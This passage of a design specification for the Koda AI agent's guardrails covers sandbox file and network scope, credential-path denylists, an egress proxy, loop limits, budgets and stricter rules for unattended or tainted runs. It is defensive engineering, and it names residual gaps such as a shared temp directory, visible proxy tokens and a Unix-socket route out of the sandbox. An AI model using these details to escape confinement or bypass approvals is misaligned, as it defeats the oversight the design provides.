| Target                      | Mechanism                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                    | Network                                                                                                                                                                                                                                                                                                                                                                                                                                                                                   | Security boundary                                                                                                                                                                                      |
| --------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| macOS                       | `@anthropic-ai/sandbox-runtime` (Seatbelt)                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                   | only through the egress proxy (§5.11)                                                                                                                                                                                                                                                                                                                                                                                                                                                     | yes (library is beta; labelled "best effort")                                                                                                                                                          |
| Linux                       | `sandbox-runtime` (bubblewrap); needs `bwrap` and unprivileged user namespaces                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               | network namespace + egress proxy                                                                                                                                                                                                                                                                                                                                                                                                                                                          | yes when available                                                                                                                                                                                     |
| Windows                     | none by default; `sandbox-runtime` Windows (alpha) opt-in after a one-time elevated install                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  | not enforced                                                                                                                                                                                                                                                                                                                                                                                                                                                                              | **no** — labelled "Commands run with your full user rights"                                                                                                                                            |
| SSH host, agentless (R70 3) | the host's own mechanism, detected per host by L24b's probe: bubblewrap with working unprivileged user namespaces on Linux, Seatbelt (`sandbox-exec`) on macOS. L24b §5.7 runs each `execute` inside it with this section's profile, built on the desktop for the host's paths and sent in the command's stdin script, always in its own network namespace. `~/.koda/` is denylisted (§5.9) except three paths bound into the sandboxed command: `~/.koda/bin/<sha256>/` and `~/.koda/runtime/` read-only, and that command's own door (L24b §5.7). Windows hosts and hosts where the probe finds no working mechanism: none | through the desktop's egress proxy, relayed into the sandbox over the SSH connection (L24b §5.7). Where L24b reports the relay unavailable on that host, a sandboxed command has no network; a blocked connection on a Linux host raises an `egress` approval with the reason `host_network`, and Allow once runs that one call (R4799) with the host's network unconfined (bubblewrap `--share-net` for that call only; every other call keeps its own namespace), which the card states | **yes** when the mechanism is active ("Sandbox on {host}", best effort as the local rows); otherwise **no**: "No sandbox" card; tainted `execute` always asks, unattended `execute` asks as in step 22 |
| SSH host, remote Core       | the host Core applies its own OS row above (Linux, macOS, Windows), with its own egress proxy                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                |                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           | as that row                                                                                                                                                                                            |
| CLI runtimes                | per L05 §5.9 (whether Koda wraps the CLI is decided there)                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                   | per L05 §5.9                                                                                                                                                                                                                                                                                                                                                                                                                                                                              | per L05 §5.9                                                                                                                                                                                           |

**Filesystem scope of a sandboxed process.** Write: the write roots of §5.9 (minus git internals)
and the run temp dir. Read: the read roots of §5.9, the run temp dir, and **toolchain paths** —
system directories (`/usr`, `/bin`, `/sbin`, `/lib*`, `/dev`, `/etc` minus the denylist,
`/System`, `/private/etc`, `/private/var/select`, `/Library` minus `~/Library/Keychains`, `/Applications`, `/nix/store`, Homebrew, MacPorts and hosted tool cache prefixes),
user toolchain installs (`~/.local/bin`, `~/.nvm`, `~/.volta`, `~/.fnm`, `~/.bun`, `~/.deno`,
`~/.pyenv`, `~/.rbenv`, `~/.rustup`, `~/.cargo/bin`, `~/go/bin`, `~/.sdkman`), the user's git
configuration files (`~/.gitconfig`, `~/.config/git/`), and package caches (`~/.npm`,
`~/.cache/pip`, `~/.cache/pnpm`, `~/Library/Caches/pnpm`, `~/.yarn/berry/cache`, `~/.m2/repository`,
`~/.gradle/caches`, `~/go/pkg/mod`, `~/.cargo/registry`), which are **read-only** (core3#13). The
rest of the home directory (other repositories, `~/.config/*`, documents) is **not** readable, and
neither are the directories outside the toolchain paths that hold other people's or other runs'
data where they exist: `/mnt`, `/media`, `/srv`, `/tmp`, `/var/tmp`, `/run/user`, `/Volumes`,
`/Users/Shared` and the per-user temp roots (`/private/tmp`, `/private/var/tmp`,
`/private/var/folders`) (adv-m3 guardrails #10). The sandbox library's own directory and its
per-command bridge sockets under the temp root are read back by exact name. Deny reads from
`/` by default, then allow these paths as literals, including those containing pattern characters.
On macOS the shell and developer tools need the system selector and permission to read the
`/var` symlink itself. Its `/private/var` target stays restricted. Linux retains the kernel
interfaces that bubblewrap provides. Other mounts and directories
such as `/var/lib`, `/data` and non-toolchain content of `/opt` remain outside the scope (R176).
The user adds read paths with
`guardrails.sandboxReadExtra`. The denylist applies inside every one of these.

**Per-worktree package caches.** Shared caches are used by the user's own shells and IDE outside any
sandbox, so a confined command must not be able to plant an artefact there. Each sandboxed command
gets a writable overlay cache at `<run temp root>/cache/<wtr>` (kept for the worktree's life,
deleted with it, L20), exported through `npm_config_cache`, `PIP_CACHE_DIR`, `GOMODCACHE`,
`CARGO_HOME` (with `bin` linked read-only to the user's), `GRADLE_USER_HOME`, `YARN_CACHE_FOLDER`,
`PNPM_STORE_DIR` and `MAVEN_OPTS=-Dmaven.repo.local=…`; the shared caches stay readable as a
fallback source where the tool supports one.

**Instruction files and CI configuration.** A confined command may create, change and check out
the instruction files in §5.15 effect 2, skill folders and manifests, `.github/workflows/**`,
`.gitlab-ci.yml` and `.husky/**`. Koda preserves the files on disk. The pre-command decision still
applies. Its approval cannot grant the Core permission to consume any resulting instructions.

Match whole components under each write root using the host's directory
separator (R3830). The inventory applies these rules on Windows too. A
backslash in a POSIX filename is literal. Only the rule comparison uses
slash-separated names. File keys and verified identities keep their original
meaning.

Before spawn and on exit, Koda inventories the write roots, run temp directory and overlay cache
asynchronously. The walk has no entry cap and includes tracked files, hidden directories and
dependencies. It never descends through a symlink. For a linked instruction it fingerprints a
regular target verified inside these roots. It treats children of linked instruction directories
as instructions when they appear in the real tree. Koda never follows an external instruction link
to fingerprint its target.

The private `sandbox_commands` journal saves the pre-command inventory until reconciliation.
Until every overlapping scan finishes, Workspace readers also withhold new or changed regular
files in those roots. Such a file can be the target of an instruction link even under an ordinary
name. Unchanged ordinary files stay readable. After the orphan reaper, the Core
reconciles unfinished scans before releasing those reads. Failure leaves the command pending.
After a command with changes, one transaction records the changed files and requests one
nonblocking `instructions.write` review (§5.8). The card shows the file count. It includes no
command text, contents or paths. The Core clears the temporary inventory after reconciliation.

An import or foreign restore closes the source machine's unfinished scans without visiting
their paths (L02 §4.4). It retains recorded instruction fingerprints in quarantine and clears
their approval links. A subsequent local command can submit the files for review.

Workspace file reads, copies, listings, glob, search and project or skill loaders use this same
gate. This includes ignore rules. An unreadable or unapproved `.gitignore` has no effect on
listings or searches. Load it through the regular bounded reader and check both the path
and the file identity. A hard link to a reviewed file only contributes rules for its approved
bytes. A final symlink never grants read access. When the ripgrep adapter has a review
gate, it disables automatic ignore discovery. The Core applies the workspace pattern
subset to verified `.gitignore`, `.ignore` and `.rgignore` files under the search root.
A path or file-identity match selects the latest published record, regardless of when
earlier reviews were answered. Allow once permits the exact recorded SHA-256, including
for a page read. Pending, denied, expired, cancelled or missing reviews keep that version in
quarantine. Changing the bytes invalidates the grant. A later command can submit another version
for review. CLI tools in the sandbox and host applications still see the files on disk.

Fail closed: on macOS and Linux, if the sandbox cannot start, `execute` is denied
(`sandbox_unavailable`, step 9) with a reason (`bwrap_missing`, `socat_missing`,
`rg_missing`, `userns_restricted`, `helper_failed`, `seatbelt_failed`; message key `guardrails.sandbox.reason.<reason>`) until the user turns on `allowUnsandboxed` for that target (`unsandboxed_targets`, §2.4; Settings,
local-only, default off; default on for the local Windows target, where no sandbox exists). On Ubuntu 23.10 and later, AppArmor restricts
unprivileged user namespaces; the first time Koda meets `userns_restricted` it shows the
`guardrails.sandbox.ubuntu_userns` message with the two fixes the packaging owner documents (L29:
the AppArmor profile the `deb` installs, or the documented sysctl) and the option to continue
without a sandbox.

The executor uses the same verified target as the decision. An active sandbox always wins.
When confinement is unavailable the executor requires an effective `allowUnsandboxed` for
that target, including the local Windows default. A pending approval does not retain a
revoked setting. Failure to launch a confined command never retries it without confinement.

On Linux the launcher uses `exec` for the library's single bubblewrap invocation. The
recorded group leader must be the sandbox supervisor. A separate waiting shell can exit
while the supervisor still owns the output pipes. Stop and the kill switch both wait for
process accounting to finish before the same target can execute again (L08 §5.6).

The status comes from a probe, not from the library's dependency check (which sees binaries
only): on Linux `bwrap` must start a user, PID and network namespace (`/bin/true` inside), the
library's seccomp helper (`apply-seccomp`, which runs every confined command) must start its own
nested user namespace inside them (`bwrap … -- <helper> /bin/true`; an AppArmor policy that admits
bubblewrap but strips its children's capabilities, such as Ubuntu's `bwrap-userns-restrict`, refuses
it: `userns_restricted`, since every confined command would fail; when bubblewrap cannot start the
helper's file at all the reason is `helper_failed`, because then the installation is damaged and no
setting of the system helps, R5261). Where the kernel refuses, the probe asks once more with a copy of
the same bubblewrap in `<data dir>/sandbox/` (R5671). That profile of Ubuntu 26.04 belongs to the path
`/usr/bin/bwrap`; the copy keeps the profile of its parent, and the installed Koda has one that allows
user namespaces (L29 §5.1). When both parts start with it, the status is `active` and the library gets the
copy as its `bwrapPath`. A Koda without a profile gains nothing by it and stays `userns_restricted`. The
copy is compared with the program of the system at each probe, so an update comes along, and it lies in the
folder that every agent is denied. And
`socat`, which bridges the namespace to the egress proxy, must exist, and ripgrep, which the library runs on Linux to expand deny patterns into concrete paths, must run (`rg_missing`). Koda does not rely on `rg` being on the user's PATH: it passes the library the ripgrep it ships (`@vscode/ripgrep`, unpacked from the asar in a packaged app) through the library's `ripgrep` config (the seccomp helper and the agent for Java programs the same way, as `seccomp.applyPath` and `javaAgentJarPath`, R5260), and the probe runs that same command with `--version`, so probe and spawn use one binary; on macOS `sandbox-exec` must
run a trivial profile. Until the probe has answered, the status is `unavailable`, and a call of a run waits for the answer before it is decided (R5715). The library
(`@anthropic-ai/sandbox-runtime`, evidence in `docs/testing/verify-log.md`) confines a command
asynchronously, so confinement happens in L06's `ProcessSpawner` (`sandboxed: true` with the
profile), and any failure there refuses the command (`sandbox_unavailable`), never runs it bare.
The profile is built per command from the run's scope (the runner's roots, run temp dir and
overlay cache; the gitdirs of the write roots, for a linked worktree its gitdir and the common dir
that holds `config` and `hooks`;
`guardrails.sandboxReadExtra`), with its own egress listener.
Residual: the library keeps `/tmp/claude` writable for every confined command and shared between
them; Koda points `TMPDIR`, `TMP` and `TEMP` at the run's own temp directory instead. The `mktemp` of
macOS looks at none of them when it gets no path, and its own folder belongs to every program of the
person, so a confined command may not write there: the `shell` tool tells the model to give
`mktemp "$TMPDIR/x.XXXXXX"` (R5670). The helper's
directory is read-only in every profile (an install or checkout under the denied home would hide
it). Koda does not fall back to the library's helper-less mode (`allowAllUnixSockets`) where the
helper's namespace is refused: that mode keeps bubblewrap's filesystem and network namespaces but
no longer blocks `socket(AF_UNIX)`, so a command could connect to any Unix socket its view of the
filesystem reaches (the session bus and `systemd --user` under `/run/user/<uid>`, a container
engine, an X11 or agent socket) and have a process started outside the sandbox; the status stays
`unavailable` instead.

A detected host mechanism that fails to start for a command fails closed exactly like the local
rows (`sandbox_unavailable` with the reason L24b reports), until the user turns on
`allowUnsandboxed` for that host (`guardrails.setAllowUnsandboxed { value, hostId? }`; the
acknowledgement below applies). The sandbox status of each host is shown in `guardrails.state.sandbox`
and in the Hosts page.

For a permission callback that will execute outside Koda confinement,
set `details.noSandbox` to true on the command approval (R3271). Store
this in the existing details array as the reserved `approval.flag.noSandbox`
row. Keep the flag out of display rows. The pending card shows the localized
warning once, even when the native sandbox is active. Show the complete warning above
the answer options in compact mode even when other rows are hidden (R3279). Older cards and
native calls still use the target status.

Without an active sandbox (a Windows desktop without the opt-in, an agentless host without a working
mechanism, L24b §5.7): read-only classification is off, tainted `execute` always asks (step 14),
unattended `execute` asks as in step 22 (an `applies_unattended` rule applies only once the target
is acknowledged, below), egress for shell is not enforced, and every `execute` approval card carries
the "no sandbox" detail, whatever the reason of the question is (R4800). **Acknowledgement**: turning `allowUnsandboxed` on (on any target: the switch only matters once
the sandbox is unavailable, and the acknowledgement must exist before then), and on a target
without an active sandbox choosing `full-access` or creating an `applies_unattended` rule, requires
a one-time acknowledgement (`unsandboxed_targets.ack_at` of that target) of the text
`guardrails.unsandboxed.ack`: an approved command runs with the user's full rights and can read or
change Koda's own data, including these guardrails (§7). The acknowledgement and the switch are
**per execution target** (core4#10, R72): one `unsandboxed_targets` row per target key (`local`
or the host's `hst_` id), each with its own `allow_unsandboxed`, `ack_at`, `ack_source` (`guardrails` or the `fac_…` id)
and row MAC (§5.19); acknowledging the local Windows target says nothing about an agentless host, and
the reverse. A CLI `full-access` acknowledgement (L05 §5.15, `ack_source = fac_…`) credits only the
targets whose `koda_sandbox` row N it listed; it never acknowledges another target.
When the submitted rows include this limitation, sign the target credit in the same
transaction and preserve its effective `allow_unsandboxed` value (R2641). Turning
`allowUnsandboxed` off is a narrowing and may be done from any principal that may change settings;
turning it on, and acknowledging, only at `local-desktop`. Until a target is acknowledged, the
effective mode of runs on it is capped at `auto-edit` and `applies_unattended` rules scoped to it
are refused (`guardrail.unsandboxed_ack_required`).

### 5.11 Egress

The rules below govern run commands. A sandboxed MCP server uses a separate
credential on the same proxy and only the hosts in its consented configuration
(L15 §5.4, R1420).

- Sandboxed processes reach the network only through a Core-run HTTP/SOCKS proxy that allows the
  union of the default list, the hosts of the session repo's remotes, user entries of
  `egress_hosts` (global, agent, repo), and the hosts of active, enabled, MAC-valid `host` allow
  rules of `guardrail_rules` that apply to the run's agent (created by "Always allow" on an
  `egress` approval, §5.7.1; they count as `write-capable`). A rule in `pending_confirmation`, a
  rule while the vault is not `unlocked` (§5.19) and an `ask` rule allow nothing; an `ask` `host`
  rule makes a connection to that host ask even when a list allows it. Every entry has a class:

  | Class           | Meaning                                                                                                                                                               | Default hosts                                                                                                                                                                                              |
  | --------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
  | `fetch-only`    | serves fixed content and makes no outbound request derived from the URL; does not accept uploads with credentials a command can carry (core3#6)                       | `pypi.org files.pythonhosted.org static.crates.io index.crates.io repo.maven.apache.org codeload.github.com objects.githubusercontent.com`                                                                 |
  | `write-capable` | accepts uploads, pushes or publishes (anyone's token works), fetches from other servers on request (a relay such as `proxy.golang.org`), or its capability is unknown | `registry.npmjs.org registry.yarnpkg.com crates.io rubygems.org github.com gitlab.com proxy.golang.org sum.golang.org`; the session repo's remotes; every user entry unless the user marks it `fetch-only` |

- Apply repository entries only to the repository of the run's active,
  reviewed checkout. Derive remote hosts from the same local or worktree
  Git settings used for the review. Count supported HTTPS and SSH fetch
  and push URLs. A filesystem path grants no network destination. Treat
  remote hosts as `write-capable`, subject to `ask` rules. Recheck the
  grant for each connection. A lost, revoked or mismatched checkout grants
  no connection (R2364).
- The proxy takes a plain HTTP request apart and sends it again, so each request of a connection is
  judged by itself and no site receives the proxy credentials. `CONNECT` and SOCKS are raw tunnels to
  the one host that was judged (R4510). A client has 10 s to say what it wants. After that both
  sides of a tunnel may be silent for as long as they like, and a client that ends its side first
  still gets the answer (R4840). The status line and the headers of an answer are the site's: a reason
  that is no plain text is left out, and an answer that cannot be passed on (a number below 200, an
  upgrade, a header with a control character) is a `502`. The proxy for a browser does the same (R5746).
- A listener for a browser gives a proof that the browser uses it: an address below `.invalid` with a
  random name, which it answers itself once and only for the credentials of that browser, without a
  request to the network (L23 §5.1, R5224).
- **Tainted or unattended runs** get only `fetch-only` hosts (plus user entries marked
  `fetch-only`). A `write-capable` host is reachable there only after an `egress` approval for that
  run. Attended, untainted runs get both classes. The classification is reviewed every release;
  a host whose upload capability is not established is `write-capable`.
- A blocked connection is recorded (`egress.blocked`) and listed in the tool result as
  `blocked_hosts`; Koda then raises an `egress` approval "Allow network access to <host>": Allow
  once (this run), Always allow (creates an agent-scoped `host` rule, §5.7.1, with the rule
  lifecycle of §5.8.2 item 5 and §5.8.3: from a device it is `pending_confirmation` and lets only
  this run connect; never offered in unattended runs, nor in tainted runs for a `write-capable`
  host), Deny. No approval answer writes `egress_hosts`; only `guardrails.addEgressHost`
  (local-only) does. A native run raises its `egress` approvals (one per host per run) when the
  step's tool calls have ended, moves to `waiting_approval` and waits for the answers before the
  next model call; Allow once is the answered approval itself, which the proxy's policy reads for
  that run and host (M3 N2). For several blocked hosts the driver asks one at a time.
  The next host stays queued until the previous one is answered. The driver takes a request
  only while running, after the card and state transition commit. A resumed drive handles any
  remaining requests before its next model call (adv-m3 r2 N9).
- **Local commands.** The proxy listens on one loopback port; each process group gets its own
  listener identity with a 128-bit random token, given only in that command's proxy variables
  (`HTTP_PROXY`, `HTTPS_PROXY` in both letter cases, `ALL_PROXY` as `socks5h://`, each with
  `koda:<token>@`). It speaks HTTP `CONNECT`, plain HTTP forwarding and SOCKS5 with
  username/password authentication; a connection without a known token is refused (`407`, or the
  SOCKS authentication failure). On Linux the variables point at the bridge ports inside the
  command's network namespace, which forward to this port. Allowed hosts are resolved by the proxy
  and a private, carrier-grade NAT, loopback, link-local, metadata, multicast or reserved address,
  an address of this host's own interfaces, and an IPv6 answer (compressed or expanded) that carries such an IPv4 address
  (mapped, compatible, NAT64; 6to4 and Teredo always) are refused as by L03's SSRF guard
  (adv-m3 guardrails #11). Destination names are checked against the DNS grammar before the
  policy sees them, a name that ends in a number is read as an address, as a browser reads it
  (`127.1`; R4854), and plain-HTTP forwarding sends the allowed authority as `Host`, never the
  client's (#20). Entries and `host` rules match like every host matcher (`*.example.com`; #21). The token is
  visible in the command line of the confined process to other processes of the same OS user
  (residual: those can reach the network without the sandbox anyway).
- The egress proxy reports, per process group, whether any connection was made; L08 uses it for
  shell taint (§5.15). The result is the taint source, so the session is tainted when the command
  ends, before its result is read: a command is never refused by its own connections (an
  `npm install` fetching the packument and then the tarball), and the commands after it get the
  tainted lists. A running background job reports the connection live, for its `job_output` pages.
  On macOS the proxy variables name Koda's listener at `127.0.0.1` (it binds IPv4 loopback only),
  which the Seatbelt profile's `localhost:<port>` rule admits.
- Native network tools (`web_fetch`, `web_search`, integrations, MCP over HTTP, forge APIs) are not
  bound by this list; they are bound by the L03 SSRF guard and, while tainted, the URL rule (step
  23).
- **Browser contexts (L23).** The egress proxy runs one extra listener per browser context of L23,
  on a loopback port bound to that context only (its own per-context token in the proxy
  credentials). It does not apply the host lists above: it applies L23 §5.1's address rules —
  the destination is resolved and the resolved IP is checked at connect time (private, link-local
  and metadata ranges refused as in L03's SSRF guard), Koda's own loopback ports are refused, and
  loopback ports L20 detected for the session's coding processes and hosts on the egress list are
  let through. Metadata, link-local and unspecified addresses stay refused even then, as in L03
  §5.11 (R4521). It proxies plain HTTP, `CONNECT` tunnels and WebSocket upgrades. It sends each
  plain request on its own connection, so that a site never sees the credentials of the listener. A
  refused connection is recorded as `egress.blocked` with `context: 'browser'`, once for each host
  and at most 200 times for each context (R4522); page navigation decisions stay L23's.
- **Per-forward credentials on macOS hosts (L24b §5.7).** The same credential mechanism covers the
  TCP remote forward a macOS SSH host's Seatbelt sandbox uses to reach this proxy: each forward has
  its own token, given only in that command's proxy variables
  (`http://koda:<token>@127.0.0.1:<port>`), and a connection arriving on the forward without it is
  refused, so another user of the host cannot use the forward. A command on a Linux host gets such a
  token too, although nobody else can reach its door.

### 5.12 Loop limits

| Limit                                                   | Value                                                                                                                        | When reached                                          |
| ------------------------------------------------------- | ---------------------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------- |
| Steps per run (model calls + tool calls)                | the agent's `max_steps_per_run` (L10 §2 owns the default and range)                                                          | `limit` approval "Continue for another N steps?"      |
| Wall time per attended run                              | the agent's `max_run_minutes` (L10 §2)                                                                                       | `limit` approval                                      |
| Wall time per unattended run                            | `min(agent max_run_minutes, automation max run time (L18), guardrails.limits.unattendedWallMinutes)`; setting 30 min (1–240) | `limit` approval (expires → `held(approval-expired)`) |
| Identical consecutive calls (same tool + `args_digest`) | `identicalCalls` = 3 run; the next returns `guardrail.repeated_call` unexecuted (2–10)                                       | —                                                     |
| `guardrail.repeated_call` results in one run            | `repeatedCallResults` = 3 (1–10)                                                                                             | run fails `loop_detected`                             |
| Consecutive failed tool calls                           | `consecutiveFailures` = 10 (3–50)                                                                                            | `limit` approval                                      |

Wall time counts only time in `running`; time in `waiting_*`, `held` and `paused` does not count.
When a steer closes a pending input, the clock resumes if the run returned to `running`.
A stop leaves the clock stopped (L06 rows 16 and 17, adv-m3 r2 N7).
For a `limit` approval, the private `subject_ref` holds `steps`, `wall_time` or
`consecutive_failures`. Retry copies this cause. A fresh drive applies an unused `continue`
to that counter only, granting another step or time allowance or resetting the failure streak.
A model step started after the request consumes the grant. Older rows without a cause retain
the original steps fallback. An unrecognized cause grants nothing (adv-m3 r2 N8).
A run whose counters were never begun (a resume that skipped the seeding) takes no step and no
call. The adapter propagates a missing counter failure to the driver before admission,
including parallel read groups (adv-m3 guardrails #16).
The automation editor (L18) cannot set a value above `unattendedWallMinutes`. Limit approvals never
create rules. Durations use the monotonic clock within a process and persisted start times across
restarts.

### 5.13 Budgets

R792. A duplication prepares one covered ticket for the new agent-day budget
and the copied grant keys. Both owners sign inside the agent writer. Neither
can commit independently.

**Seeded rows and ranges** (the only place these numbers are defined):

| Scope             | Seeded default                                                | Basis default | Range (money) | Period                               |
| ----------------- | ------------------------------------------------------------- | ------------- | ------------- | ------------------------------------ |
| `run`             | 5,000,000 µUSD ($5) and `limit_tokens` 2,000,000, enabled     | `equivalent`  | $0.01–$1,000  | the root run and all its descendants |
| `agent-day`       | 25,000,000 µUSD ($25), enabled, `agent_id` NULL (every agent) | `billable`    | $0.01–$10,000 | calendar day in the user's time zone |
| `workspace-month` | none (off) until set from the Reports budget card             | `billable`    | $1–$1,000,000 | calendar month in the user's zone    |

`limit_tokens` range: 100,000–100,000,000. A per-agent row (`agent_id` set) overrides the default
row of its scope for that agent. Setting or removing a budget is `local-only`.

An out-of-run batch checks the workspace month and, when attributed, the agent day. Do not
assign a synthetic run. A known next-call cost must fit the remaining allowance. When no usable
rate is available, preserve the unknown cost and check for a period already at its limit. Local
operations stay exempt (R327).

The local period changes at the first instant of the next workspace day (L21 §5.6). On
`power.resumed` the Core checks the current date, publishes one `budget.changed` for each
applicable row if the date changed (month rows only when the month changed), and schedules
the next midnight from the current clock. A wake before midnight also resets that timer.
L06 §4.2 checks held runs independently on each pass, including at startup.

**Basis.** `billable` counts money actually charged: `billedMicro` of L21 `spend` (the sum of
`billed_micro`, L21 §2.1: API keys). `equivalent` counts `billedMicro + equivalentMicro` (the sum
of `billed_micro + equivalent_micro`), i.e. charged money plus the API-equivalent cost of
subscription rows (L21 §5.3, §5.4); local models count 0 in both. So subscription CLI runs **are** bounded by the run budget
(`equivalent`), and are not counted in the money-oriented day and month budgets.

**Unpriced calls.** Ledger rows with `cost_micro` NULL (custom endpoints without a price rule,
unknown models, runtimes that report tokens but no cost), and rows with `cost_micro` = 0 on a source
other than `local` (a catalogue price of 0, such as a free hosted model, or a wrong refresh), count 0
money; their input + output tokens count against the run's `limit_tokens`, and crossing it has the
same effect as crossing the money limit, for every next call of the run, priced or not (adv-m3
guardrails #25). Local models (source `local`) are bounded by steps and wall time only. The pre-call evaluation below treats such a model as unpriced. Runtimes that report no usage at all are bounded by L05 §5.9's duration cap.

**Spend and attribution.** Spend comes from L21 `usage.spend` (which reads `usage_hourly` for day
and month). It has only what the ledger has: a call that is on its way is not in it, and counts as
"Calls at the same time" below says. Every ledger row a run causes counts for that
run's root run, including workers, sub-agents, compaction and tool-model calls (L21 attributes
them through `root_run_id`).

**Host runs (remote-Core mode, L24b §5.17; edge3#8).** At dispatch L09 computes the bundle's
`{ runCapMicroUsd, runCapTokens, basis, periodCapMicroUsd }`: `runCapMicroUsd` = what remains of the run budget in
its basis (null when no run budget is on, R4900); `runCapTokens` = what remains of its `limit_tokens` for unpriced calls; `periodCapMicroUsd` = the smallest remaining amount among the agent-day and
workspace-month budgets that apply (null when none does). The host enforces both: crossing the run
cap raises a `budget` approval (`extend` adds the caps of the bundle once more, on both sides, R4951); crossing the period cap holds the host
run `budget`, which no card lifts — only a new period cap the desktop sends after its own budget
changes (raised, disabled or rolled over, R35). While a host run is non-terminal, each desktop
budget it counts against adds **committed spend** = the cap sent for that budget − the run's
mirrored spend so far (in that budget's basis), so the cap and the mirrored rows are never counted
twice; once the run is terminal and its rows are mirrored, only the rows count. Concurrent local
and host runs therefore cannot overshoot a budget together.

A context summary is a native call. Each part is evaluated at its own model and output
limit, using the latest spend including any preceding parts. Standalone summaries without a
run use the agent and workspace periods (R453, L07 §5.5).

**Evaluation.** Before every native model call and every priced tool call:
`projected = spent + max cost of the next call`, where max cost = input tokens × input price +
the request's `maxOutputTokens` × output price (L04 price rule); for an unpriced model the same
token sum is compared with `limit_tokens`. **Output clamp** (core3#12): when the projection exceeds
the remaining run budget, the engine first lowers the request's `maxOutputTokens` to what the
remaining budget buys after the input cost, with a floor of 4,096 tokens (or the profile's maximum
when that is lower); only when the call does not fit even at the floor does the `budget` approval
fire. A clamped call that stops at its limit is continued by the model loop as usual (L04). On every `usage.recorded` L09 updates `budget_state`:
crossing `warn_ratio` emits `budget.warned` once per period; crossing the limit emits
`budget.exceeded` once per period.

**Calls at the same time (R5755).** The estimate of an allowed call counts as spent in every budget
that the call belongs to (its tree, its agent's day, the month) from its check until its ledger row
is written, or until it ended without one. These reservations are in memory
(`budgets/reservations.ts`) and end with the Core. A row takes the place of its reservation in one turn, so
no check sees both or neither; the batches of an embedding give back their part one by one. A
retry, a fallback model and an extension end the reservation of the attempt before them.

- **The ledger alone decides who is asked or held.** A call that does not fit what is spent asks or
  holds as above. One that only does not fit because of the others changes nothing for the person:
  its run stays `running` and waits until a reservation ends, a limit is raised or more is allowed,
  and is checked again. The output clamp counts the reservations too, down to the same floor. A
  title, a handoff and a consolidation wait for their whole answer instead.
- A stop, an abort, a quit and the kill switch end the wait. There is no deadlock: a reservation is
  held only while a request is at the vendor, never while a tool or a worker runs or a person is
  asked. A large call can be passed by smaller ones that fit.
- This holds for each native call: steps, summaries, titles, handoffs, memory, OCR, transcription,
  speech and embeddings, and for workers of both kinds. Media with an unknown price reserves
  nothing. An external runtime names no estimate, so its turns are checked against the ledger alone.
- What a person sees (`spentMicroUsd`, `state`), the alerts, the holds and the caps of a bundle
  stay ledger numbers. Runs on hosts count as `Host runs` says and are in no reservation of the
  desktop; a host does the same with the caps it was given. A bundle that is computed while calls
  are on their way does not know them, so both together can pass the limit by those calls.

**Effects.**

| Crossed                          | Native runtime (before the call)                                                                                                                                                        | External runtime (after `usage.reported`)                         |
| -------------------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------- |
| `run` (money or tokens)          | run → `waiting_approval` with a `budget` approval: **Allow $X more** (`extend`: X = the run limit, and the token limit again, added to `run_budget_extensions`) or **Stop**             | hard kill with L05 §5.12 timings, then the same `budget` approval |
| `agent-day` or `workspace-month` | run → `held(budget)`; no approval. Back to `queued` (L06 §4.1 row 29, on `budget.changed`) when the period rolls over, the limit is raised above spend, or the budget is disabled (R35) | hard kill, then the same hold                                     |

R3259. External turns check the ledger before sending and on every usage report. They have no
native output clamp. Drain the interrupted turn and release its lease before parking. Re-read
the total including any late reports, prioritizing a period hold over a run extension. A retry
after extension or rollover checks all limits again before resuming.

The UI says for external runtimes "Budgets stop the CLI after the turn that crosses them" (L05).

### 5.14 Unattended policy

A run is **unattended** when its root run was initiated by `system` (schedule, event, automation,
routine, workflow rule) or `webhook:*`, including **Run now** and **test** runs of an automation
or routine (`automations.test`, L18; R47: the instruction was written ahead of time and no one
watches the conversation). Delegated, worker and
agent-task runs inherit `unattended` from their root run. Runs a person starts from the desktop or a
paired device are attended; device-started runs are capped at `auto-edit` (§5.1).

| Aspect                                       | Attended     | Unattended                                                                                                                                                                                                                                                                                                                                   |
| -------------------------------------------- | ------------ | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Effective mode ceiling                       | as chosen    | `auto-edit`, or lower per runtime (L05 §5.7: `ask` on `codex` and `acp`, core3#9); `full-access` is never used                                                                                                                                                                                                                               |
| `execute send spend delete publish computer` | base table   | always ask (step 22), except allow rules with `applies_unattended`; never for `spend` or opaque commands                                                                                                                                                                                                                                     |
| Approval expiry                              | §5.8.1       | §5.8.1                                                                                                                                                                                                                                                                                                                                       |
| Wall-time limit                              | §5.12        | §5.12                                                                                                                                                                                                                                                                                                                                        |
| Egress                                       | both classes | `fetch-only` only (§5.11)                                                                                                                                                                                                                                                                                                                    |
| Tainted at start                             | no           | `webhook:*` and event triggers: yes (payload); schedule and user-written routine: no; Run now and test: yes when the run carries a payload (work3#11); an agent-written routine and `routine_run_now`: yes (§5.6.1); any run whose previous run's summary, handoff note or `{{last_run}}` it carries and that ended tainted: yes (§4.3, R56) |
| Rules created from cards                     | yes          | no (`always-allow` not offered)                                                                                                                                                                                                                                                                                                              |

`applies_unattended` can be set only by `local-desktop` in Settings or in the automation editor
(L18), never from an approval card, so a nightly "run tests and post to #eng" works only after the
user explicitly allows `npm test` and the `#eng` recipient for unattended use.

**Automation recipient rules.** In the automation editor the user may add `recipient` allow rules
with `automation_id` set and `applies_unattended = 1` (source `automation_editor`). Such a rule
applies only to runs of that automation, and a `send` matching it is a pre-authorised send (§5.2
step 10a) — this is how an event automation replies to a fixed channel without waiting. While the
run is tainted the send qualifies only with clean content: every URL free under §5.15 effect 3 or
